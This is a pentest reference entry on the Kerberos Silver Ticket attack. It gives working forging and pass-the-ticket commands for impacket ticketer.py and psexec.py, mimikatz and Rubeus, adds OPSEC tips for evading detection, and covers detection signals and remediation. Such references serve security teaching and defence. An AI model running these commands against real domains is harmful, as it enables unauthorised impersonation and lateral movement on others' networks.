---
id: AD-SILVER-TICKET
title: "Silver Ticket (Forged Service Ticket)"
category: active-directory
attack: ["T1558.002", "T1550.003"]
platforms: ["windows", "linux", "ad"]
tags: ["kerberos", "silver-ticket", "forged-ticket", "service-ticket", "pass-the-ticket"]
tools: ["impacket", "mimikatz", "rubeus"]
risk: high
---
# Silver Ticket (Forged Service Ticket)

> **ATT&CK:** T1558.002, T1550.003 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

A silver ticket is a forged Kerberos service ticket (TGS) encrypted with the target service account's own key - typically a computer account's NT/AES key for CIFS, HOST, or a service SPN. Unlike a golden ticket (forged with krbtgt), it never touches a domain controller, so the attacker impersonates any user to one specific service on one host with no DC interaction. It requires the service account's key plus the domain SID, making it a stealthy post-compromise persistence and lateral-movement primitive.

## Commands

```bash
# PowerView: obtain the domain SID required to build the ticket (or use lookupsid.py).
Get-DomainSID
# Forge a CIFS service ticket for the target host as the chosen user (RC4); writes <IMPERSONATE_USER>.ccache.
ticketer.py -nthash <SERVICE_ACCOUNT_NTHASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN> -spn cifs/<TARGET_FQDN> <IMPERSONATE_USER>
# Forge with the AES key instead so the ticket etype matches an AES-only domain and is less anomalous.
ticketer.py -aesKey <SERVICE_ACCOUNT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> -spn cifs/<TARGET_FQDN> <IMPERSONATE_USER>
# Load the forged ticket and execute against the target via its CIFS SPN.
export KRB5CCNAME=<IMPERSONATE_USER>.ccache ; psexec.py -k -no-pass <DOMAIN>/<IMPERSONATE_USER>@<TARGET_FQDN>
# mimikatz: presence of /target and /service (not /krbtgt) makes this a silver ticket, injected into the session.
kerberos::golden /sid:<DOMAIN_SID> /domain:<DOMAIN> /target:<TARGET_FQDN> /service:cifs /rc4:<MACHINE_ACCOUNT_HASH> /user:<IMPERSONATE_USER> /ptt
# Rubeus silver-ticket forgery injected into the current logon session.
Rubeus.exe silver /service:cifs/<TARGET_FQDN> /rc4:<MACHINE_ACCOUNT_HASH> /sid:<DOMAIN_SID> /user:<IMPERSONATE_USER> /domain:<DOMAIN> /ptt
```

## Detection & OPSEC

the defining stealth property is that no DC is contacted - there is no 4768/4769 on any domain controller for the forged TGS, so DC-centric Kerberos monitoring is blind. The signal is on the target host: a 4624 logon and service access with no corresponding TGS-REQ at the DC, PAC anomalies (invalid/forged PAC when the service validates it), RC4 (etype 0x17) tickets in an AES environment, and abnormally long ticket lifetimes (Impacket/mimikatz default ~10 years). Enabling PAC validation forces the service to call the DC, re-exposing the activity. Using the AES key and realistic lifetimes is quieter; it is scoped to one host and SPN.

## Remediation

The forgery relies on a static service-account secret, so rotate service and computer account passwords regularly - ensure machine account password rotation (default 30 days) is not disabled, and prefer group Managed Service Accounts (gMSA) with automatic 120-character rotation; rotating the key instantly invalidates any silver ticket forged from the old one. Disable RC4 for Kerberos (AES-only) so forged RC4 tickets stand out and the attacker needs the harder-to-obtain AES key. Enforce Kerberos PAC signature validation (KB5020805 hardening) so services verify tickets with the DC. Monitor target hosts for logons with no matching DC 4769, for tickets with excessive lifetimes, and keep service accounts out of high-privilege groups.

## References

- https://attack.mitre.org/techniques/T1558/002/
- https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets/silver
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/silver-ticket

